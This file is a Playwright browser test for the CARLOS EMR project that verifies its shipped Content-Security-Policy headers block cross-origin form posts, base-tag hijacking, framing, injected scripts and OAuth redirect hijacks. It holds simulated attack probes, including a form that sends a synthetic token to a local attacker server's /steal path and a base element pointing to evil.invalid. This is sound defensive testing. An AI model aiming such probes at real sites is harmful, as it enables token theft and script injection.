#!/usr/bin/env node
/* Copyright (c) 2026 CARLOS Contributors. SPDX-License-Identifier: AGPL-3.0-or-later */
'use strict';

/**
 * Standalone Chromium browser verification for CARLOS EMR enforcing CSP policies (#6642 / #6891).
 *
 * Reads the shipped baseline CSP strings directly from ResponseDefaultsFilter.java, ScriptPolicyTag.java,
 * EFormContentSecurityPolicy.java, and debian/assets/nginx/conf.d/carlos-emr-site-http.conf so the
 * browser checks cannot drift from production configuration, then exercises real Chromium CSP
 * enforcement over loopback HTTP servers:
 *   1. Standard routes enforce frame-ancestors 'self', base-uri 'self', object-src 'none', and
 *      form-action 'self' (blocking cross-origin form posts, base hijacking, plugin loads, and
 *      cross-origin framing while allowing normal same-origin form submission).
 *   2. OAuth consent exact-origin form-action allows 303 redirects to the registered client
 *      callback origin while blocking redirects to any unregistered origin.
 *   3. Nonce-based view policy (annotateDocument.jsp pattern) runs nonce-bearing bootstrap
 *      scripts while blocking injected inline scripts and cross-origin form submission.
 *   4. The policy of <carlos:scriptPolicy/> runs the script files of CARLOS and the actions that
 *      they register, and blocks inline scripts, on… attributes, javascript: addresses, text that
 *      is run as a program, and scripts of other origins.
 *
 * Run: npm run test:http-policy-csp-playwright  (no Tomcat, no database)
 * Optional: CSP_SCREENSHOT_DIR=/tmp/csp-shots   (saves PNG verification evidence)
 */

const assert = require('node:assert/strict');
const crypto = require('node:crypto');
const fs = require('node:fs');
const http = require('node:http');
const path = require('node:path');
const { chromium } = require('playwright');
const h = require('./lib/playwright-harness');

const ROOT = path.resolve(__dirname, '..');
const FILTER_JAVA = path.join(ROOT, 'src', 'main', 'java', 'io', 'github', 'carlos_emr',
  'carlos', 'utility', 'ResponseDefaultsFilter.java');
const EFORM_CSP_JAVA = path.join(ROOT, 'src', 'main', 'java', 'io', 'github', 'carlos_emr',
  'carlos', 'eform', 'EFormContentSecurityPolicy.java');
const ANNOTATE_JSP = path.join(ROOT, 'src', 'main', 'webapp', 'WEB-INF', 'jsp',
  'documentManager', 'annotateDocument.jsp');
const SCRIPT_POLICY_JAVA = path.join(ROOT, 'src', 'main', 'java', 'io', 'github', 'carlos_emr',
  'carlos', 'utility', 'tld', 'ScriptPolicyTag.java');
const CARLOS_PAGE_JS = path.join(ROOT, 'src', 'main', 'webapp', 'js', 'carlosPage.js');
const NGINX_SMART_HTTP = path.join(ROOT, 'debian', 'assets', 'nginx', 'conf.d', 'carlos-emr-smart-http.conf');

function readShippedPolicies() {
  const filterSrc = fs.readFileSync(FILTER_JAVA, 'utf8');
  const eformSrc = fs.readFileSync(EFORM_CSP_JAVA, 'utf8');
  const annotateJspSrc = fs.readFileSync(ANNOTATE_JSP, 'utf8');
  const nginxSrc = fs.readFileSync(NGINX_SMART_HTTP, 'utf8');

  const baseNoForm = filterSrc.match(/BASELINE_CONTENT_SECURITY_POLICY_WITHOUT_FORM_ACTION\s*=\s*"([^"]+)"/);
  assert.ok(baseNoForm, 'ResponseDefaultsFilter must define BASELINE_CONTENT_SECURITY_POLICY_WITHOUT_FORM_ACTION');
  assert.ok(
    filterSrc.includes('BASELINE_CONTENT_SECURITY_POLICY_WITHOUT_FORM_ACTION + "; form-action \'self\'"'),
    'ResponseDefaultsFilter baseline CSP must append form-action \'self\'',
  );
  const baseline = `${baseNoForm[1]}; form-action 'self'`;
  assert.ok(
    nginxSrc.includes(`default "${baseline}";`),
    `carlos-emr-smart-http.conf default CSP must match Java baseline (${baseline})`,
  );
  assert.ok(
    eformSrc.includes("form-action 'self'"),
    'EFormContentSecurityPolicy.RENDERED_FORM must enforce form-action \'self\'',
  );
  assert.ok(
    annotateJspSrc.includes('request.setAttribute("cspNonce", cspNonce);'),
    'annotateDocument.jsp must expose cspNonce request attribute',
  );
  const annotateMatch = annotateJspSrc.match(
    /response\.setHeader\("Content-Security-Policy",\s*"([^"]+)"\s*\+\s*cspNonce\s*\+\s*"([^"]+)"\);/,
  );
  assert.ok(annotateMatch, 'annotateDocument.jsp must emit a nonce-based Content-Security-Policy header');
  const annotateCspTemplate = `${annotateMatch[1]}\${NONCE}${annotateMatch[2]}`;
  for (const required of ["script-src 'self' 'nonce-${NONCE}'", "object-src 'none'", "base-uri 'none'", "form-action 'self'", "frame-ancestors 'self'"]) {
    assert.ok(annotateCspTemplate.includes(required), `annotateDocument.jsp CSP must contain ${required}`);
  }
  const scriptPolicy = fs.readFileSync(SCRIPT_POLICY_JAVA, 'utf8').match(/POLICY = "([^"]+)"/);
  assert.ok(scriptPolicy, 'ScriptPolicyTag must define POLICY');
  return { baseline, baseNoForm: baseNoForm[1], annotateCspTemplate, scriptPolicy: scriptPolicy[1] };
}

function gotoLocal(page, origin, pathname, options = { waitUntil: 'load' }) {
  assert.match(origin, /^http:\/\/127\.0\.0\.1:\d+$/, `Expected loopback origin, got ${origin}`);
  assert.ok(pathname.startsWith('/'), `Expected root-relative pathname, got ${pathname}`);
  // nosemgrep: javascript.playwright.security.audit.playwright-goto-injection.playwright-goto-injection -- origin is validated as a local 127.0.0.1 test server and pathname is root-relative
  return page.goto(`${origin}${pathname}`, options);
}

function listenServer(handler) {
  return new Promise((resolve, reject) => {
    const server = http.createServer(handler);
    server.once('error', reject);
    server.listen(0, '127.0.0.1', () => {
      const addr = server.address();
      resolve({
        server,
        origin: `http://127.0.0.1:${addr.port}`,
        close: () => new Promise((done) => {
          server.closeAllConnections?.();
          server.close(() => done());
        }),
      });
    });
  });
}

async function capture(page, dir, filename) {
  if (!dir) return;
  fs.mkdirSync(dir, { recursive: true });
  await page.screenshot({ path: path.join(dir, filename), fullPage: true });
}

let browser;
let servers = [];

h.runCheck({
  name: 'http-policy-csp',
  async run({ cancellation }) {
    const { baseline, baseNoForm, annotateCspTemplate, scriptPolicy } = readShippedPolicies();
    const screenshotDir = process.env.CSP_SCREENSHOT_DIR || '';
    const attackerHits = [];
    const callbackHits = [];
    const sameOriginPosts = [];

    const attacker = await listenServer((req, res) => {
      attackerHits.push({ method: req.method, url: req.url });
      res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
      res.end('<!doctype html><title>Attacker</title><h1>Unexpected external reach</h1>');
    });
    servers.push(attacker);

    const oauthCallback = await listenServer((req, res) => {
      callbackHits.push({ method: req.method, url: req.url });
      res.writeHead(200, {
        'Content-Type': 'text/html; charset=utf-8',
        'Content-Security-Policy': "default-src 'none'; style-src 'unsafe-inline'",
      });
      res.end('<!doctype html><title>OAuth Callback Received</title><style>body{font-family:sans-serif;padding:24px;background:#eefaf2;color:#114b2b}</style>'
        + '<h1>Registered OAuth Callback Reached</h1><p id="cb-status">303 redirect completed under exact-origin form-action CSP.</p>');
    });
    servers.push(oauthCallback);

    const nonce = crypto.randomBytes(16).toString('base64url');
    const app = await listenServer((req, res) => {
      const url = new URL(req.url, 'http://127.0.0.1');
      if (url.pathname === '/carlos/provider/providercontrol') {
        res.writeHead(200, {
          'Content-Type': 'text/html; charset=utf-8',
          'Content-Security-Policy': baseline,
        });
        res.end(`<!doctype html><html lang="en"><head><meta charset="utf-8"><title>CARLOS Baseline CSP Check</title>
<style>body{font-family:sans-serif;padding:24px;background:#f8fafc;color:#0f172a}.card{border:1px solid #cbd5e1;border-radius:8px;padding:16px;margin:12px 0;background:#fff}code{background:#e2e8f0;padding:2px 6px;border-radius:4px}</style>
</head><body>
<h1>CARLOS Baseline Enforcing CSP Verification (#6642 / #6891)</h1>
<p>Header: <code>${baseline}</code></p>
<div class="card">
  <h2>Same-origin clinical form</h2>
  <form id="sameOriginForm" method="post" action="/carlos/clinical/save">
    <input name="note" value="Synthetic routine follow-up">
    <button id="sameOriginSubmit" type="submit">Save Same-Origin</button>
  </form>
</div>
<div class="card">
  <h2>Blocked cross-origin form exfiltration probe</h2>
  <form id="externalForm" method="post" action="${attacker.origin}/steal">
    <input name="token" value="SYNTHETIC-TOKEN">
    <button id="externalSubmit" type="submit">Submit External</button>
  </form>
</div>
<div class="card" id="violationLog">Violations recorded: <span id="violationCount">0</span><ul id="violationList"></ul></div>
<script>
window.__cspViolations = [];
document.addEventListener('securitypolicyviolation', (e) => {
  window.__cspViolations.push({ directive: e.effectiveDirective, blockedURI: e.blockedURI });
  document.getElementById('violationCount').textContent = String(window.__cspViolations.length);
  const li = document.createElement('li');
  li.textContent = e.effectiveDirective + ' -> ' + e.blockedURI;
  document.getElementById('violationList').appendChild(li);
});
</script>
</body></html>`);
        return;
      }
      if (url.pathname === '/carlos/clinical/save' && req.method === 'POST') {
        req.resume();
        sameOriginPosts.push(url.pathname);
        res.writeHead(200, {
          'Content-Type': 'text/html; charset=utf-8',
          'Content-Security-Policy': baseline,
        });
        res.end('<!doctype html><title>Saved</title><style>body{font-family:sans-serif;padding:24px;background:#eefaf2;color:#114b2b}</style><h1 id="saved-banner">Same-origin clinical form saved cleanly</h1>');
        return;
      }
      if (url.pathname === '/carlos/ws/oauth/authorize' && req.method === 'GET') {
        const target = url.searchParams.get('target') === 'attacker' ? 'attacker' : 'registered';
        const csp = `${baseNoForm}; form-action 'self' ${oauthCallback.origin}`;
        res.writeHead(200, {
          'Content-Type': 'text/html; charset=utf-8',
          'Content-Security-Policy': csp,
        });
        res.end(`<!doctype html><title>OAuth Consent CSP</title>
<style>body{font-family:sans-serif;padding:24px;background:#f8fafc;color:#0f172a}</style>
<h1>OAuth Consent Exact-Origin Form-Action (#6642)</h1>
<p>Policy: <code>${csp}</code></p>
<form id="scopeForm" method="post" action="/carlos/ws/oauth/authorize?target=${target}">
  <button id="approveBtn" type="submit">Authorize</button>
</form>
<script>
window.__cspViolations = [];
document.addEventListener('securitypolicyviolation', (e) => {
  window.__cspViolations.push({ directive: e.effectiveDirective, blockedURI: e.blockedURI });
});
</script>`);
        return;
      }
      if (url.pathname === '/carlos/ws/oauth/authorize' && req.method === 'POST') {
        req.resume();
        const target = url.searchParams.get('target') === 'attacker'
          ? `${attacker.origin}/hijack?oauth_verifier=SYNTHETIC`
          : `${oauthCallback.origin}/callback?oauth_token=SYNTHETIC&oauth_verifier=OK`;
        res.writeHead(303, { Location: target, 'Content-Security-Policy': baseline });
        res.end();
        return;
      }
      if (url.pathname === '/carlos/documentManager/AnnotateDocument') {
        const csp = annotateCspTemplate.replace('${NONCE}', nonce);
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Content-Security-Policy': csp });
        const nonceHtml = [
          '<!doctype html><title>Nonce CSP</title>',
          '<h1>Document Annotation Viewer Nonce CSP</h1>',
          '<p id="nonce-status">pending</p>',
          // nosemgrep: javascript.lang.security.audit.unknown-value-with-script-tag.unknown-value-with-script-tag -- nonce is generated via crypto.randomBytes(16).toString('base64url') in this local Playwright fixture
          `<script nonce="${nonce}">`,
          'window.__nonceRan = true;',
          'window.__cspViolations = [];',
          "document.addEventListener('securitypolicyviolation', (e) => window.__cspViolations.push(e.effectiveDirective));",
          "document.getElementById('nonce-status').textContent = 'Authorized nonce script executed';",
          '</script>',
          '<script>window.__injectedRan = true;</script>',
        ].join('\n');
        res.end(nonceHtml);
        return;
      }
      if (url.pathname === '/carlos/js/carlosPage.js') {
        res.writeHead(200, { 'Content-Type': 'text/javascript; charset=utf-8' });
        res.end(fs.readFileSync(CARLOS_PAGE_JS));
        return;
      }
      if (url.pathname === '/carlos/js/finished.js') {
        res.writeHead(200, { 'Content-Type': 'text/javascript; charset=utf-8' });
        res.end(`window.__ran = ['file'];
window.__cspViolations = [];
document.addEventListener('securitypolicyviolation', (e) => window.__cspViolations.push(e.effectiveDirective));
carlosPage.on('click', { 'check.save': () => window.__ran.push('action') });
document.getElementById('late').innerHTML = '<img src="/carlos/missing.png" onerror="__ran.push(1)" alt="">';
try { new Function('window.__ran.push("text")')(); } catch (refused) { window.__evalRefused = refused.name; }`);
        return;
      }
      if (url.pathname === '/carlos/finished') {
        // Two headers, as the tag adds its own to the one of all pages.
        res.writeHead(200, {
          'Content-Type': 'text/html; charset=utf-8',
          'Content-Security-Policy': [baseline, scriptPolicy],
        });
        res.end(`<!doctype html><html lang="en"><head><title>Page with the script policy</title>
<script src="/carlos/js/carlosPage.js"></script>
<script src="/carlos/js/finished.js" defer></script>
<script src="${attacker.origin}/other.js"></script>
</head><body>
<button type="button" id="action" data-on-click="check.save">Save</button>
<button type="button" id="handler" onclick="__ran.push('handler')">Old handler</button>
<a id="address" href="javascript:void(__ran.push('address'))">Old address</a>
<div id="late"></div>
<script>window.__ran = ['inline'];</script>
</body></html>`);
        return;
      }
      res.writeHead(404);
      res.end('not found');
    });
    servers.push(app);

    const framer = await listenServer((req, res) => {
      res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
      res.end(`<!doctype html><title>Cross-Origin Framer</title><iframe id="framed" src="${app.origin}/carlos/provider/providercontrol"></iframe>`);
    });
    servers.push(framer);

    cancellation.throwIfCancelled();
    const launchOptions = { headless: true, args: ['--no-sandbox'], ...h.NO_PLAYWRIGHT_SIGNAL_HANDLING };
    if (process.env.CHROME_PATH) {
      launchOptions.executablePath = process.env.CHROME_PATH;
    }
    browser = await chromium.launch(launchOptions);
    cancellation.throwIfCancelled();
    const context = await browser.newContext({ viewport: { width: 1200, height: 800 } });
    const page = await context.newPage();

    // 1. Standard route: external form-action, base-uri, and object-src blocked; same-origin form succeeds.
    await gotoLocal(page, app.origin, '/carlos/provider/providercontrol');
    await page.click('#externalSubmit', { noWaitAfter: true });
    await page.evaluate(() => {
      const base = document.createElement('base');
      base.href = 'https://evil.invalid/';
      document.head.appendChild(base);
      const obj = document.createElement('object');
      obj.data = '/carlos/fake.swf';
      document.body.appendChild(obj);
    });
    await page.waitForFunction(() => window.__cspViolations.length >= 3, { timeout: 5000 });
    const violations = await page.evaluate(() => window.__cspViolations);
    const directives = new Set(violations.map((v) => v.directive));
    assert.ok(directives.has('form-action'), `Expected form-action violation, got: ${JSON.stringify(violations)}`);
    assert.ok(directives.has('base-uri'), `Expected base-uri violation, got: ${JSON.stringify(violations)}`);
    assert.ok(directives.has('object-src'), `Expected object-src violation, got: ${JSON.stringify(violations)}`);
    assert.equal(attackerHits.length, 0, 'External form exfiltration must never reach attacker origin');
    await capture(page, screenshotDir, '01-baseline-csp-blocks-form-base-object.png');
    console.log('PASS baseline CSP blocks external form-action, base-uri, and object-src');

    // Reload a clean page and verify same-origin clinical form submission succeeds without CSP violation.
    await gotoLocal(page, app.origin, '/carlos/provider/providercontrol');
    await Promise.all([
      page.waitForURL(`${app.origin}/carlos/clinical/save`),
      page.click('#sameOriginSubmit'),
    ]);
    assert.equal(sameOriginPosts.length, 1);
    assert.match(await page.locator('#saved-banner').innerText(), /saved cleanly/i);
    await capture(page, screenshotDir, '02-same-origin-form-succeeds.png');
    console.log('PASS same-origin clinical form submission succeeds under form-action self');

    // 2. OAuth consent exact-origin form-action: registered callback succeeds; unregistered attacker blocked.
    await gotoLocal(page, app.origin, '/carlos/ws/oauth/authorize?target=registered');
    await Promise.all([
      page.waitForURL((u) => u.origin === oauthCallback.origin && u.pathname === '/callback'),
      page.click('#approveBtn'),
    ]);
    assert.equal(callbackHits.length, 1);
    await capture(page, screenshotDir, '03-oauth-registered-callback-allowed.png');
    console.log('PASS OAuth 303 redirect to registered callback origin succeeds');

    await gotoLocal(page, app.origin, '/carlos/ws/oauth/authorize?target=attacker');
    await page.click('#approveBtn', { noWaitAfter: true });
    await page.waitForFunction(() => window.__cspViolations.some((v) => v.directive === 'form-action'), { timeout: 5000 });
    assert.equal(attackerHits.length, 0, 'Unregistered OAuth redirect target must be blocked by form-action');
    console.log('PASS OAuth 303 redirect to unregistered origin is blocked by form-action');

    // 3. Cross-origin framing blocked by frame-ancestors 'self'.
    const framePage = await context.newPage();
    await gotoLocal(framePage, framer.origin, '/');
    await framePage.waitForTimeout(300);
    assert.ok(framePage.frames().length >= 2, 'Expected cross-origin iframe element to be attached');
    const framedUrl = framePage.frames()[1].url();
    assert.ok(!framedUrl.startsWith(app.origin),
      `Expected cross-origin iframe to be blocked by frame-ancestors 'self', got frame URL: ${framedUrl}`);
    await framePage.close();
    console.log('PASS cross-origin iframe blocked by frame-ancestors self');

    // 4. Nonce-based script-src policy (pinned from annotateDocument.jsp) executes nonce script and blocks injected inline script.
    await gotoLocal(page, app.origin, '/carlos/documentManager/AnnotateDocument');
    const nonceResult = await page.evaluate(() => ({
      nonceRan: Boolean(window.__nonceRan),
      injectedRan: Boolean(window.__injectedRan),
      violations: window.__cspViolations,
    }));
    assert.equal(nonceResult.nonceRan, true, 'Nonce-bearing script must execute');
    assert.equal(nonceResult.injectedRan, false, 'Injected inline script without nonce must be blocked');
    await capture(page, screenshotDir, '04-nonce-csp-blocks-injected-script.png');
    console.log('PASS nonce-based script-src executes authorized script and blocks injected inline script');

    // 5. The policy of a finished page: its files and their actions run, everything else does not.
    await gotoLocal(page, app.origin, '/carlos/finished');
    await page.click('#handler');
    await page.click('#address');
    await page.click('#action');
    // The script hears of the refused address and of the attribute that it has added itself, not of those before it.
    await page.waitForFunction(() => ['script-src-attr', 'script-src-elem'].every((v) => window.__cspViolations.includes(v)));
    const finished = await page.evaluate(() => ({ ran: window.__ran, evalRefused: window.__evalRefused }));
    assert.deepEqual(finished.ran, ['file', 'action'], 'Only the script files of the page and their actions may run');
    assert.equal(finished.evalRefused, 'EvalError', 'A text must not be run as a program');
    assert.equal(attackerHits.length, 0, 'A script of another origin must not be requested');
    await capture(page, screenshotDir, '05-script-policy-of-a-finished-page.png');
    console.log('PASS the script policy of a page runs its files and actions and nothing else');

    await context.close();
    await browser.close();
    browser = null;
  },
  async cleanup() {
    if (browser) {
      await browser.close();
      browser = null;
    }
    const toClose = servers;
    servers = [];
    await Promise.all(toClose.map((s) => s.close()));
  },
});
